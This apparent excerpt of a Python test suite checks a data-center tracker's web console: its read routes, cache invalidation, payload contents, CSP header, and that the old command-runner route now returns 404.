"""The console's HTTP surface, and the boundary that keeps it safe.

Most of this file is about the runner. The read side is a thin wrapper over
modules that already have their own tests, but `POST /api/run` turns a JSON body
into a subprocess, and everything that stops that being a remote shell is
asserted here: the catalog rejects what it does not know, argv is a list built
from validated flags, a command that spends money needs its name typed back, and
two runs cannot overlap.
"""

from __future__ import annotations

import datetime as dt
import json
import os
import re
import sys
import threading
from html.parser import HTMLParser
from http.client import HTTPConnection
from pathlib import Path

import pytest

from tracker.db import init_db, session_scope
from tracker.ingest.records import IngestRecord, RiskRecord, SourceRecord
from tracker.upsert import upsert_record
from tracker.vocab import TRACKED_FIELDS
from tracker.webui import assets, catalog
from tracker.webui import server as server_module
from tracker.webui.runner import Busy, Runner
from tracker.webui.server import Console, Handler

T0 = dt.datetime(2026, 1, 10, 12, 0, 0)

#: How often a test server's loop checks whether it has been asked to stop.
#: `serve_forever` looks once per `poll_interval`, half a second by default, and
#: `shutdown()` blocks until it next does — so every server here spent 0.51 s
#: stopping: 84 fixture teardowns and six servers started inside a test, about
#: 45 s of the suite. `tracker serve` keeps the default; nothing waits on it there.
FAST_POLL = {"poll_interval": 0.01}


@pytest.fixture
def seeded_db(tmp_path, migrated_copy):
    """A real database file with one fully-populated project."""
    path = migrated_copy(tmp_path / "tracker.db")
    engine, _ = init_db(path)
    with session_scope(engine) as session:
        upsert_record(
            session,
            IngestRecord(
                project={
                    "company": "Microsoft",
                    "name": "Fairwater",
                    "city": "Mount Pleasant",
                    "state": "WI",
                },
                sources=[
                    SourceRecord(
                        url="https://news.microsoft.com/fairwater/",
                        source_type="company_filing",
                        fetched_at=T0,
                        excerpt="The campus will draw 900 MW.",
                        claims={
                            "name": "Fairwater",
                            "company": "Microsoft",
                            "city": "Mount Pleasant",
                            "state": "WI",
                            "mw_planned": 900.0,
                            "phase": "construction",
                        },
                        quotes={"mw_planned": "will draw 900 MW"},
                    )
                ],
                risks=[
                    RiskRecord(
                        category="transmission",
                        severity="material",
                        summary="Two 345-kV upgrades outstanding.",
                        quote="must complete two 345-kilovolt upgrades",
                        source_url="https://news.microsoft.com/fairwater/",
                    )
                ],
            ),
        )
    return path


@pytest.fixture
def server(seeded_db):
    """A live console on an ephemeral loopback port."""
    from http.server import ThreadingHTTPServer

    console = Console(seeded_db)
    handler = type("Bound", (Handler,), {"console": console})
    httpd = ThreadingHTTPServer(("127.0.0.1", 0), handler)
    httpd.daemon_threads = True
    thread = threading.Thread(target=httpd.serve_forever, kwargs=FAST_POLL, daemon=True)
    thread.start()
    try:
        yield httpd.server_address, console
    finally:
        httpd.shutdown()
        httpd.server_close()
        console.close()


def headers_for(address, path):
    """Response headers, lowercased, for the cache-policy assertions."""
    conn = HTTPConnection(*address, timeout=30)
    conn.request("GET", path)
    response = conn.getresponse()
    response.read()
    conn.close()
    return {k.lower(): v for k, v in response.getheaders()}


def request(address, path, method="GET", body=None):
    conn = HTTPConnection(*address, timeout=30)
    payload = json.dumps(body) if body is not None else None
    conn.request(method, path, body=payload, headers={"Content-Type": "application/json"})
    response = conn.getresponse()
    raw = response.read().decode("utf-8")
    conn.close()
    try:
        return response.status, json.loads(raw)
    except ValueError:
        return response.status, raw


# --- the read surface -------------------------------------------------------


def test_dataset_carries_the_shape_the_page_expects(server):
    address, _ = server
    status, data = request(address, "/api/dataset")
    assert status == 200
    # Every key here is read by `app.js` or by the Map view (`views-map.js`).
    for key in (
        "projects",
        "totals",
        "tracks",
        "riskTrack",
        "riskCategories",
        "riskSeverities",
        "phases",
        "sourceWeight",
        "gaps",
        "kwPerH200",
        "version",
    ):
        assert key in data, f"{key} missing from the dataset"
    assert data["totals"]["projects"] == 1
    # The index the maps and the pickers read: identity and the headline numbers,
    # and nothing a reader has to click a row to see.
    listed = data["projects"][0]
    assert listed["name"] and listed["state"]
    assert "prov" not in listed and "sources" not in listed
    # The company's one name and its key, which the map, the cards and the watch
    # picker print and group by (`company.display_names`).
    assert (listed["company_name"], listed["company_slug"]) == ("Microsoft", "microsoft")


def test_the_shell_payload_ships_nothing_the_page_does_not_read(server, seeded_db):
    """`queue`, `failed`, `feeds`, `required` and `exposure` rode on every load.

    Measured on a copy of production they were 113 KB of the raw payload, and
    nothing in `app.js` or the vendored map code reads any of them — they were
    views the console had and lost, carried forward because `light()` was built
    by copying `build()`. The terminal interface does draw them, and it still
    gets them from `build()`.
    """
    from tracker.db import open_db, session_scope
    from tracker.webui import assets
    from tracker.webui.dataset import build

    unread = ("queue", "failed", "feeds", "required", "exposure")
    address, _ = server
    _status, data = request(address, "/api/dataset")
    for key in unread:
        assert key not in data, f"{key} is back in the shell payload"

    front_end = "".join(
        (assets.STATIC_ROOT / name).read_text(encoding="utf-8")
        for name in ("app.js", "views-map.js")
    )
    for key in unread:
        assert f"data.{key}" not in front_end, key

    with session_scope(open_db(seeded_db), commit=False) as session:
        whole = build(session, db_path=str(seeded_db), schema_version=1)
    assert all(key in whole for key in unread), "the terminal interface still reads them"


def test_the_light_index_always_carries_risks(server):
    """Every row carries the array, so a reader of it never meets a missing one.

    The Map view reads it to say an obstacle is blocking a campus. It guards
    itself, but the old map elements did not and drew nothing when one row lacked
    it; the payload keeps the promise either way.
    """
    address, _ = server
    _status, data = request(address, "/api/dataset")
    assert data["projects"], "expected at least one project"
    for project in data["projects"]:
        assert isinstance(project["risks"], list)


def test_the_light_index_carries_open_obstacles_and_the_project_page_all(server, seeded_db):
    """The map and the capex breakdown ask only what is open. Obstacles were half of the
    payload every visit loads first, and 1,656 of the 6,008 sent on 2026-12-23 were
    closed; a closed one is drawn on the campus's own page, which loads its own."""
    from sqlalchemy import select

    from tracker.db import open_db
    from tracker.models import Risk

    with session_scope(open_db(seeded_db, readonly=False)) as session:
        project_id = session.scalars(select(Risk.project_id)).one()
        said = {"project_id": project_id, "severity": "blocking", "summary": "Settled."}
        session.add(Risk(category="water", status="resolved", **said))
        session.add(Risk(category="permitting", status="superseded", **said))
    address, _ = server
    [listed] = request(address, "/api/dataset")[1]["projects"]
    assert [(r["category"], r["status"]) for r in listed["risks"]] == [("transmission", "open")]
    page = request(address, f"/api/project?id={project_id}")[1]["project"]
    assert {r["status"] for r in page["risks"]} == {"open", "resolved", "superseded"}


def test_a_table_row_carries_the_two_things_the_page_cannot_compute(server):
    """Moved off /api/dataset with the rest of the per-project detail.

    The tier and the sentence behind a value are what the underline under it
    means, and they must arrive **with the row** — hovering is instant, and a
    fetch on mouseover would make the provenance system feel optional.
    """
    address, _ = server
    _status, page = request(address, "/api/projects")
    project = page["rows"][0]
    assert project["standing"]["tracks"], "per-track standing must come from the backend"
    assert project["prov"]["mw_planned"]["quote"] == "will draw 900 MW"
    assert project["prov"]["mw_planned"]["quote_is_exact"] is True


def test_dataset_carries_the_capex_rollup(server):
    """The buyer axis, and the duplicate warning that belongs beside it.

    On its own route since the rollup was measured at 304ms of the shell
    payload's 406ms — five views of six were paying for arithmetic they never
    show.
    """
    address, _ = server
    _status, capex = request(address, "/api/capex")
    assert set(capex) >= {
        "coverage",
        "positions",
        "years",
        "year_columns",
        "quarter_columns",
        "as_of_year",
        "suspect",
        "duplicates",
    }
    # `evidence` names what raised each pair. Five classes, and they are not equal —
    # one carries an unattended merge and another is a word — so the class arrives
    # computed rather than being inferred in the browser.
    assert set(capex["duplicates"]) == {
        "groups",
        "double_counted_mw",
        "shared_blocks",
        "evidence",
        "group_evidence",
    }
    # And the class each group is best described by arrives named, not ranked in the
    # browser: five classes where one permits an unattended merge and another is a
    # word is exactly the judgement `docs/architecture.md` says is computed once.
    for group in capex["duplicates"]["group_evidence"]:
        assert set(group) == {"ids", "kind", "label"}
        assert group["label"]
    # The browser renders the column list; it never computes one of its own.
    assert all(isinstance(y, int) for y in capex["year_columns"])
    # Microsoft is a hyperscaler in the company list, so it is its own customer.
    position = next(p for p in capex["positions"] if p["key"] == "microsoft")
    assert position["self_built"] == 1
    assert position["mw_planned"] == 900.0
    # The disclosure fields ride on positions, not on `duplicates`, so the
    # exact-set assertion above stays true.
    assert position["investment_excluded_usd"] == 0
    assert position["duplicate_rows_skipped"] == 0
    # Groups carry ids only; the page looks the rows up in `projects` rather than
    # being sent a second copy that can disagree with the first.
    assert all(isinstance(i, int) for g in capex["duplicates"]["groups"] for i in g)


def test_a_programme_total_says_so_rather_than_just_being_amber(tmp_path):
    """Both causes of 待确认 sit at one tier, and they need opposite work.

    An unquoted value needs another source. A programme total quoted in an
    article about one campus needs correcting — going looking for a citation
    would find one, and it would still be the wrong number. The ingest path
    records which it is; this proves the console can still tell.
    """
    from tracker.ingest.crawl import SCALE_NOTE_FIELD, SCALE_NOTE_MARKER, _implausible_investment
    from tracker.webui.dataset import build

    note = _implausible_investment({"investment_usd": 100_000_000_000, "mw_planned": 1200.0})
    assert note and SCALE_NOTE_MARKER in note

    path = tmp_path / "scale.db"
    engine, _ = init_db(path)
    with session_scope(engine) as session:
        upsert_record(
            session,
            IngestRecord(
                project={
                    "company": "Brookfield",
                    "name": "Paducah",
                    "city": "Paducah",
                    "state": "KY",
                },
                sources=[
                    SourceRecord(
                        url="https://example.test/paducah",
                        source_type="trade_press",
                        fetched_at=T0,
                        excerpt="The investment could total roughly $100 billion over time.",
                        claims={
                            "name": "Paducah",
                            "company": "Brookfield",
                            "city": "Paducah",
                            "state": "KY",
                            "mw_planned": 1200.0,
                            "investment_usd": 100_000_000_000,
                            "expected_online": dt.date(2028, 1, 1),
                        },
                        unconfirmed=frozenset({"investment_usd", "expected_online"}),
                        # What the gate decided, recorded per field (migration
                        # 0013). This used to be reconstructed by string-matching
                        # a marker in the project's notes, which could only ever
                        # see the scale demotion — the second field below had no
                        # way to say anything about itself.
                        unconfirmed_reasons=(
                            ("expected_online", "no_quote"),
                            ("investment_usd", "out_of_scale"),
                        ),
                    )
                ],
                notes=[note],
            ),
        )
    with session_scope(engine, commit=False) as session:
        payload = build(session, db_path=str(path), schema_version=7)

    because = payload["projects"][0]["unconfirmed_because"]
    assert because[SCALE_NOTE_FIELD]["code"] == "out_of_scale"
    assert "programme-wide total" in because[SCALE_NOTE_FIELD]["note"]

    # The distinction is the whole point: same amber tier, different work.
    assert because["expected_online"]["code"] == "no_quote"
    assert because["expected_online"]["note"] != because[SCALE_NOTE_FIELD]["note"]


def test_the_utilitys_plant_is_filed_apart_from_the_campus(tmp_path):
    """Hyperion (#10) showed Entergy's gas and solar among its own halls.

    Every sum already excluded them — a plant's nameplate output and a data
    center's IT load are different quantities — so the tranche list said one thing
    while the arithmetic below it said another, and the console's "delivering"
    figure was adding running gas units into the campus.

    Moved, not dropped: gas built *for* this campus is one of the most important
    facts about it. It belongs under power rather than under capacity.
    """
    from tracker.ingest.records import BlockRecord
    from tracker.webui.dataset import build

    path = tmp_path / "generation.db"
    engine, _ = init_db(path)
    with session_scope(engine) as session:
        upsert_record(
            session,
            IngestRecord(
                project={"company": "Meta", "name": "Hyperion", "city": "Richland", "state": "LA"},
                sources=[
                    SourceRecord(
                        url="https://example.test/hyperion",
                        source_type="trade_press",
                        fetched_at=T0,
                        excerpt="Building 1 is 200 MW; Entergy is building 2,262 MW of gas.",
                        claims={"name": "Hyperion", "company": "Meta", "state": "LA"},
                        blocks=[
                            BlockRecord(label="Building 1", mw=200.0, status="under_construction"),
                            BlockRecord(
                                label="Franklin Farms Gas Plants", mw=2262.0, status="permitting"
                            ),
                        ],
                    )
                ],
            ),
        )
    with session_scope(engine, commit=False) as session:
        payload = build(session, db_path=str(path), schema_version=7)

    project = payload["projects"][0]
    assert [b["label"] for b in project["blocks"]] == ["Building 1"]
    assert [s["label"] for s in project["serving"]] == ["Franklin Farms Gas Plants"]
    assert [s["label"] for s in project["sections"]] == ["Building 1"]
    # And it is still accounted for by name, rather than vanishing from the sums.
    reasons = {r["reason"] for r in project["accounting"]["residuals"]}
    assert "generation" in reasons


def test_a_merely_unquoted_value_claims_no_reason(server):
    """The common case must not borrow the rarer one's explanation."""
    address, _ = server
    _status, page = request(address, "/api/projects")
    assert page["rows"][0]["unconfirmed_because"] == {}


def test_reading_the_dataset_does_not_write(server, seeded_db, logical_snapshot):
    """A read route opens the database mode=ro; prove it stays untouched.

    The same guarantee the read commands carry, and it matters more here: a
    server answers requests the operator did not consciously issue. Compared
    logically rather than by bytes — see the `logical_snapshot` fixture for why a
    byte comparison is flaky under WAL.
    """
    address, _ = server
    before = logical_snapshot(seeded_db)
    for path in (
        "/api/dataset",
        "/api/health",
        "/api/publishers",
        "/api/updates",
        "/api/claims?project=1",
    ):
        assert request(address, path)[0] == 200
    assert logical_snapshot(seeded_db) == before


# --- one engine, and a cache a commit anywhere invalidates ---------------------


def _second_project(db_path):
    """A commit from another connection, the way a `tracker` command makes one."""
    from tracker.db import open_db, session_scope

    with session_scope(open_db(db_path, readonly=False)) as session:
        upsert_record(
            session,
            IngestRecord(
                project={"company": "xAI", "name": "Colossus", "city": "Memphis", "state": "TN"},
                sources=[
                    SourceRecord(
                        url="https://x.ai/colossus",
                        source_type="company_filing",
                        fetched_at=T0,
                        excerpt="Colossus will draw 300 MW.",
                        claims={
                            "name": "Colossus",
                            "company": "xAI",
                            "city": "Memphis",
                            "state": "TN",
                            "mw_planned": 300.0,
                        },
                    )
                ],
            ),
        )


def test_the_console_opens_the_database_once_rather_than_per_request(server):
    """Every request used to build a new engine: three metadata queries and a read
    of every migration file first (~6 ms), and the engines were never disposed —
    twelve SQLite connections open after a hundred requests, measured. Counted here
    as new DB-API connections, which a per-request engine makes every time."""
    from sqlalchemy import event
    from sqlalchemy.pool import Pool

    connected: list[int] = []

    def count(*_args) -> None:
        connected.append(1)

    address, _ = server
    event.listen(Pool, "connect", count)
    try:
        for _ in range(10):
            for path in ("/api/dataset", "/api/projects", "/api/updates", "/api/project?id=1"):
                assert request(address, path)[0] == 200
    finally:
        event.remove(Pool, "connect", count)
    assert len(connected) <= 2, f"{len(connected)} new connections for forty requests"


def test_an_unchanged_database_is_answered_from_the_cache(server, monkeypatch):
    """The four heavy reads are computed once while nothing commits."""
    from tracker import sources
    from tracker.webui import dataset

    calls: dict[str, int] = {}

    def counting(name, real):
        def wrapped(*args, **kwargs):
            calls[name] = calls.get(name, 0) + 1
            return real(*args, **kwargs)

        return wrapped

    monkeypatch.setattr(dataset, "light", counting("light", dataset.light))
    monkeypatch.setattr(dataset, "capex_bundle", counting("capex", dataset.capex_bundle))
    monkeypatch.setattr(dataset, "articles", counting("articles", dataset.articles))
    monkeypatch.setattr(sources, "survey", counting("survey", sources.survey))

    address, _ = server
    for _ in range(3):
        for path in ("/api/dataset", "/api/capex", "/api/articles", "/api/publishers"):
            assert request(address, path)[0] == 200
        request(address, "/api/capex/overview/stream", "POST", {"key": "microsoft"})
    assert calls == {"light": 1, "capex": 1, "articles": 1, "survey": 1}, (
        "the hover card shares the capex rollup rather than computing its own"
    )


def test_a_commit_from_another_process_is_seen_on_the_next_request(server, seeded_db):
    """The console is not the writer, so the cache is keyed on SQLite's own count of
    other connections' commits (`PRAGMA data_version`) rather than on a timer."""
    address, _ = server
    paths = ("/api/dataset", "/api/capex", "/api/articles", "/api/publishers")
    before = {path: request(address, path)[1] for path in paths}
    assert before["/api/dataset"]["totals"]["projects"] == 1
    assert before["/api/articles"]["totals"]["publishers"] == 1

    _second_project(seeded_db)

    assert request(address, "/api/dataset")[1]["totals"]["projects"] == 2
    buyers = {p["key"] for p in request(address, "/api/capex")[1]["positions"]}
    assert "xai" in buyers, "the capex rollup was served from before the commit"
    assert request(address, "/api/articles")[1]["totals"]["publishers"] == 2
    citations = request(address, "/api/publishers")[1]["sources"]["citations"]
    assert citations == before["/api/publishers"]["sources"]["citations"] + 1


def test_the_cache_never_carries_one_readers_account_to_another(seeded_db):
    """The shell payload is cached; who is reading it is not."""
    from http.server import ThreadingHTTPServer

    _account(seeded_db, "alice@example.com")
    _account(seeded_db, "bob@example.com")
    console = Console(seeded_db)
    handler = type("Bound", (Handler,), {"console": console})
    httpd = ThreadingHTTPServer(("127.0.0.1", 0), handler)
    httpd.daemon_threads = True
    threading.Thread(target=httpd.serve_forever, daemon=True).start()
    try:
        address = httpd.server_address
        _, alice = sign_in(address, email="alice@example.com")
        _, bob = sign_in(address, email="bob@example.com")
        for cookie, email in ((alice, "alice@example.com"), (bob, "bob@example.com")) * 2:
            _status, data = as_reader(address, cookie, "/api/dataset")
            assert data["account"]["email"] == email
    finally:
        httpd.shutdown()
        httpd.server_close()
        console.close()


def test_a_replaced_database_file_gets_a_new_engine(server, seeded_db, monkeypatch):
    """`scripts/sync_db.py` renames a new file over the old one, and a connection
    opened before the rename reads the old file for as long as it lives. The file's
    identity is checked on every use, and a different file is opened afresh.

    The identity is faked rather than the file replaced, because Windows refuses to
    rename over a file that is open — the host is where this happens for real."""
    from tracker.webui import reads

    address, console = server
    assert request(address, "/api/dataset")[0] == 200
    first = console.reads.engine()

    real = reads.file_identity
    monkeypatch.setattr(reads, "file_identity", lambda path: (*real(path)[:1], -1))
    assert request(address, "/api/dataset")[0] == 200
    assert console.reads.engine() is not first, "the replaced file is still being read"


def test_twenty_readers_at_once_cost_one_computation(seeded_db):
    """A miss is computed once however many requests arrive for it together."""
    import time as clock

    from tracker.webui.reads import ReadSide

    side = ReadSide(seeded_db)
    computed: list[int] = []

    def slow() -> str:
        computed.append(1)
        clock.sleep(0.2)
        return "answer"

    results: list[str] = []
    threads = [
        threading.Thread(target=lambda: results.append(side.cached("k", slow))) for _ in range(20)
    ]
    for thread in threads:
        thread.start()
    for thread in threads:
        thread.join()
    side.close()
    assert computed == [1]
    assert results == ["answer"] * 20


def test_an_answer_computed_across_a_commit_is_not_served_after_it(seeded_db):
    """Stored under the version read *before* computing, so a commit that lands
    mid-computation leaves an entry the next request does not match."""
    from tracker.webui.reads import ReadSide

    side = ReadSide(seeded_db)
    answers = iter(["during the commit", "after it"])

    def committing() -> str:
        _second_project(seeded_db)
        return next(answers)

    assert side.cached("k", committing) == "during the commit"
    assert side.cached("k", lambda: next(answers)) == "after it"
    side.close()


def test_the_publishers_route_answers_who_decided(server):
    """What Sources fills its "decided" column from.

    Its own route rather than a field on `/api/dataset`, which is refetched after
    every run: the survey costs about 0.24s on the live database.
    """
    address, _ = server
    status, data = request(address, "/api/publishers")
    assert status == 200
    assert data["sources"]["citations"] >= 0
    assert data["sources"]["publishers"] >= 0
    for host in data["sources"]["deciding"]:
        assert host["host"]


def test_every_publisher_that_decides_a_value_is_credited(server, seeded_db):
    """The page divides by the total it is given. It was sent the top eight and took
    their sum: on 2026-12-23 it said 41% of the values rest on one publisher where 13%
    do, and "nothing here rests on it yet" beside 1,505 that do decide values."""
    from tracker import sources
    from tracker.db import open_db

    with session_scope(open_db(seeded_db, readonly=False)) as session:
        for n in range(12):
            upsert_record(
                session,
                IngestRecord(
                    project={
                        "company": f"Co {n}",
                        "name": f"Site {n}",
                        "city": f"T{n}",
                        "state": "TX",
                    },
                    sources=[
                        SourceRecord(
                            url=f"https://paper-{n}.example/story",
                            source_type="trade_press",
                            fetched_at=T0,
                            claims={"name": f"Site {n}", "company": f"Co {n}", "mw_planned": 100.0},
                            quotes={"mw_planned": "a 100 MW campus"},
                        )
                    ],
                ),
            )
    address, _ = server
    said = request(address, "/api/publishers")[1]["sources"]
    with session_scope(open_db(seeded_db), commit=False) as session:
        survey = sources.survey(session)
    assert len(said["deciding"]) == sum(1 for h in survey.hosts if h.decisive) > 8
    assert sum(h["decisive"] for h in said["deciding"]) == said["decisions"] == survey.decisions
    counts = [h["decisive"] for h in said["deciding"]]
    assert counts == sorted(counts, reverse=True), "the page takes the first as the leader"


def _statements_for(address, path) -> int:
    """How many SQL statements one request issues, across every engine."""
    from sqlalchemy import event
    from sqlalchemy.engine import Engine

    issued: list[int] = []

    def count(*_args) -> None:
        issued.append(1)

    event.listen(Engine, "before_cursor_execute", count)
    try:
        assert request(address, path)[0] == 200
    finally:
        event.remove(Engine, "before_cursor_execute", count)
    return len(issued)


def test_the_publisher_survey_reads_every_citation_in_one_pass(server, seeded_db):
    """It read one project's citations at a time: 486 queries on a copy of
    production, 239 ms. The count is now a property of the survey, not of the
    database — asked with one project and again with two."""
    address, _ = server
    assert request(address, "/api/dataset")[0] == 200  # the engine opened, the accounts counted
    one = _statements_for(address, "/api/publishers")
    _second_project(seeded_db)  # a commit, so the next request recomputes
    assert request(address, "/api/dataset")[0] == 200
    assert _statements_for(address, "/api/publishers") == one


def test_the_updates_route_is_the_landing_page(server):
    """Signed, ranked, and honest about which clock the window is on."""
    address, _ = server
    status, data = request(address, "/api/updates?days=3650")
    assert status == 200
    assert data["watching_everything"] is True, "no watchlist means the whole database"
    assert data["days"] == 3650
    assert isinstance(data["watchlist"], list)
    assert set(data["counts"]) == {"good", "bad", "total", "notify"}
    for signal in data["signals"]:
        assert signal["sign"] in {"good", "bad", "neutral"}
        assert signal["unconfirmed"] is None, "an unquoted signal belongs in held[]"
        # Both clocks, always: one of them alone is a lie in one direction.
        assert "at" in signal and "happened" in signal


def test_the_updates_route_refuses_a_window_it_cannot_read(server):
    """A silently ignored filter and an empty week look identical on the page."""
    address, _ = server
    assert request(address, "/api/updates?days=soon")[0] == 400
    assert request(address, "/api/updates?days=0")[0] == 400
    assert request(address, "/api/updates?since=lastweek")[0] == 400


def test_a_published_console_can_read_with_a_model_without_being_writable(seeded_db):
    """The two risks are different, so they are two flags.

    The LLM panels — the briefing, `infer`, the capex overview — *read* a row and
    spend tokens. `tracker infer` has never written its answer anywhere. They were
    gated on `allow_write` anyway, so the published console refused the one thing
    it could safely offer while `--no-run` was doing double duty.

    That flag is gone — nothing here writes but a watchlist — and this is what is
    left of the argument: spending is still its own switch, so a console can be
    published with the panels off without that meaning anything else.
    """
    from http.server import ThreadingHTTPServer

    console = Console(seeded_db, allow_ai=True)
    assert console.allow_ai
    handler = type("Bound", (Handler,), {"console": console})
    httpd = ThreadingHTTPServer(("127.0.0.1", 0), handler)
    httpd.daemon_threads = True
    thread = threading.Thread(target=httpd.serve_forever, kwargs=FAST_POLL, daemon=True)
    thread.start()
    try:
        address = httpd.server_address
        # There is no command to spawn any more; the route is gone entirely.
        status, _ = request(address, "/api/run", method="POST", body={"cmd": "stats", "flags": {}})
        assert status == 404
        # The model panel is no longer refused *for being read-only*. It may still
        # fail for want of a key, which is a different answer and not a 403.
        status, _ = request(
            address, "/api/infer", method="POST", body={"project_id": 1, "confirm": "infer"}
        )
        assert status != 403, "an AI-enabled console must not refuse this as read-only"
        # And the page is told, so the panel renders as a button rather than a shrug.
        dataset = request(address, "/api/dataset")[1]
        assert dataset["allow_ai"] is True
        assert "allow_write" not in dataset, "there is nothing left for it to describe"
    finally:
        httpd.shutdown()
        httpd.server_close()


def test_the_page_is_told_which_switch_keeps_the_ai_panels_off(gated, seeded_db):
    """Two switches turn the panels off, and the page used to blame the console's
    `--no-ai` for both. A reader whose own account has them off was told the console
    lacked them, and had no reason to ask an administrator."""
    from tracker.db import open_db
    from tracker.models import Account

    address, console = gated
    _, cookie = sign_in(address)
    on = json.loads(raw(address, "/api/dataset", cookie=cookie)[2])
    assert on["allow_ai"] is True and on["ai_off"] is None

    with session_scope(open_db(seeded_db, readonly=False)) as session:
        session.query(Account).update({"ai_allowed": False})
    off = json.loads(raw(address, "/api/dataset", cookie=cookie)[2])
    assert off["allow_ai"] is False
    assert "your account" in off["ai_off"] and "administrator" in off["ai_off"]

    console.allow_ai = False
    off = json.loads(raw(address, "/api/dataset", cookie=cookie)[2])
    assert off["ai_off"] == "The AI panels are switched off on this console."
    assert "--no-ai" not in json.dumps(off)


def test_the_api_index_lists_every_route_the_handler_serves(server):
    """The index is hand-written, so a new route must be added to it deliberately.

    Written for whoever drives this from a terminal rather than a browser — an
    agent included — because "what can I ask this server?" had no answer short of
    reading `_route_get`. Hand-written for the reason `catalog.GROUPS` is: a
    derived list describes the code, and a caller needs to know what a route is
    *for*. This test is what stops it rotting.
    """
    import re

    address, _ = server
    status, data = request(address, "/api")
    assert status == 200
    assert "consoles" not in data, "there is one face now, so the index does not list two"

    documented = {route.split(" ", 1)[1] for route in data["routes"]}
    source = (Path(server_module.__file__)).read_text(encoding="utf-8")
    dispatched = set(re.findall(r'route == "(/api/[a-z/]*)"', source))
    dispatched |= set(re.findall(r'parsed\.path == "(/api/[a-z/]*)"', source))
    missing = dispatched - documented
    assert not missing, f"routes the handler serves but /api does not document: {missing}"


def test_the_read_routes_do_not_collide_with_the_ai_overview(server):
    """`/api/overview` is the POST that writes a project's AI reading.

    A second handler named `_overview` silently shadowed it — Python keeps the
    last definition — so every GET arrived at a handler expecting a body. Nothing
    reads at that path now, and this is what says so.
    """
    address, _ = server
    assert request(address, "/api/publishers")[0] == 200
    assert request(address, "/api/updates")[0] == 200
    # GET on the AI overview path is not a route at all.
    assert request(address, "/api/overview")[0] == 404


def test_the_page_references_no_external_host(gated):
    """Same guarantee `tracker export html` makes, for the same reason — and for the
    public pages too, which a stranger's browser loads before anything else."""
    address, _ = gated
    _, cookie = sign_in(address)
    status, _, shell = raw(address, "/", cookie=cookie)
    assert status == 200 and "window.DC_VIEW" in shell
    served = {"the shell": shell}
    for path in [*PUBLIC_DOCUMENTS, "/static/public/site.css", "/static/public/site.js"]:
        served[path] = raw(address, path)[2]
    for where, body in served.items():
        for host in ("unpkg.com", "cdn.jsdelivr.net", "fonts.googleapis.com", "fonts.gstatic.com"):
            assert host not in body, f"{where} reaches out to {host}"


def test_the_csp_stays_shut_except_for_framing(server):
    """The sources modal frames a cited article, so `frame-src` was added.

    Pinned here because a relaxation nobody is watching creeps: everything except
    framing must still be same-origin, and `default-src 'self'` must survive.

    **`'self'` is asserted, not assumed.** Naming `frame-src` at all replaces the
    fallback chain to `default-src`, so `frame-src https:` on its own forbade the
    console's own reader frame — the browser blocked it and the modal came up
    empty, with the only evidence in a console message nobody reads.
    """
    address, _ = server
    conn = HTTPConnection(*address, timeout=30)
    conn.request("GET", "/api/health")
    csp = conn.getresponse().headers["Content-Security-Policy"]
    conn.close()

    assert "default-src 'self'" in csp
    assert "frame-src 'self' https:" in csp
    for directive in ("script-src 'self'", "connect-src 'self'", "img-src 'self'"):
        assert directive in csp, f"{directive} was loosened along with frame-src"
    assert "frame-src *" not in csp and "frame-src http:" not in csp


def test_every_view_has_its_own_url(server):
    """A page you cannot link to, refresh or reach with the back button is a tab.

    The server does not render them differently — it stamps which view the URL
    asked for so a deep link opens on it directly instead of painting the default
    and swapping.
    """
    address, _ = server
    for path in ("/updates", "/monitor", "/projects", "/sources", "/map", "/capex"):
        status, body = request(address, path)
        assert status == 200, path
        assert f'window.DC_VIEW="{path.strip("/")}"' in body

    # Monitor's old name. Every email sent before the rename links to it.
    status, _ = request(address, "/watch-for")
    assert status in (301, 302, 303, 307, 308)

    # `/dev` was the second face, and it went with the runner. It must 404 rather
    # than fall through to the console, or a stale bookmark reads as a broken link.
    for gone in ("/dev", "/dev/", "/dev/pipeline", "/dev/commands"):
        assert request(address, gone)[0] == 404, gone


def test_an_unknown_path_is_a_404_not_the_console(server):
    """Otherwise a typo lands silently on Updates and reads as a broken link."""
    address, _ = server
    for path in ("/nonsense", "/projectss", "/dev/nope"):
        status, _ = request(address, path)
        assert status == 404, path


def test_the_server_and_the_front_end_agree_on_the_view_names(server):
    """Two lists, one truth. The server needs them to 404 an unknown path; the
    bundle needs them to draw the nav. A test is cheaper than generating one from
    the other."""
    app = (assets.STATIC_ROOT / "app.js").read_text(encoding="utf-8")
    for view in server_module.READ_VIEWS:
        assert f'["{view}", "' in app, f"{view} is routed but not in VIEWS"
    # And the other direction, which is the one that rotted: a view drawn in the
    # nav but not routed is a tab whose own URL 404s. Read out of the `VIEWS`
    # array specifically — the drawer's tabs are written the same way and are not
    # routes, so a looser pattern picks up `stats`, `blocks` and `risks`.
    import re

    block = re.search(r"const VIEWS = \[(.*?)\];", app, re.S)
    assert block, "app.js no longer declares a VIEWS array"
    drawn = set(re.findall(r'\["([a-z-]+)", "', block.group(1)))
    assert drawn == set(server_module.READ_VIEWS), f"nav={drawn} routed={server_module.READ_VIEWS}"


def test_the_claim_tables_are_not_in_the_list_payload(server):
    """They were 48% of a 19 MB response, for a table that renders one project at
    a time on a page most visits never open."""
    address, _ = server
    _status, page = request(address, "/api/projects")
    assert page["rows"], "expected at least one project"
    for project in page["rows"]:
        assert "claims_by_field" not in project
        # What the table itself still needs is still there.
        assert "prov" in project and "standing" in project


def test_a_table_row_carries_no_citation_list(server):
    """Citations were 30% of the old payload and the table shows their number.

    The articles themselves are the sources view's whole subject, and it asks for
    them on its own route — so the row carries the count and the drill-down
    carries the list, rather than every view paying for every citation.
    """
    address, _ = server
    _status, page = request(address, "/api/projects")
    row = page["rows"][0]
    assert "sources" not in row
    assert isinstance(row["n_sources"], int) and row["n_sources"] >= 1

    _status, whole = request(address, f"/api/project?id={row['id']}")
    assert len(whole["project"]["sources"]) == row["n_sources"]


def test_a_table_row_carries_no_audit_log(server, seeded_db):
    """`notes` is a project's running audit log — every duplicate warning, every
    derivation the write path explained — and nothing in the page reads it.

    Measured on a copy of production: 4.4 KB a row at the median, so a 200-row page
    was 433 KB gzipped with it and 198 KB without. It stays on the project's own
    payload, which is one row and the export shape.
    """
    from sqlalchemy import update

    from tracker.db import open_db, session_scope
    from tracker.models import Project

    with session_scope(open_db(seeded_db, readonly=False)) as session:
        session.execute(update(Project).values(notes="possible duplicate of project #284"))

    address, _ = server
    _status, page = request(address, "/api/projects")
    row = page["rows"][0]
    assert "notes" not in row
    _status, whole = request(address, f"/api/project?id={row['id']}")
    assert whole["project"]["notes"] == "possible duplicate of project #284"


def test_one_projects_claims_are_fetchable_on_their_own(server):
    address, _ = server
    _status, data = request(address, "/api/dataset")
    pid = data["projects"][0]["id"]

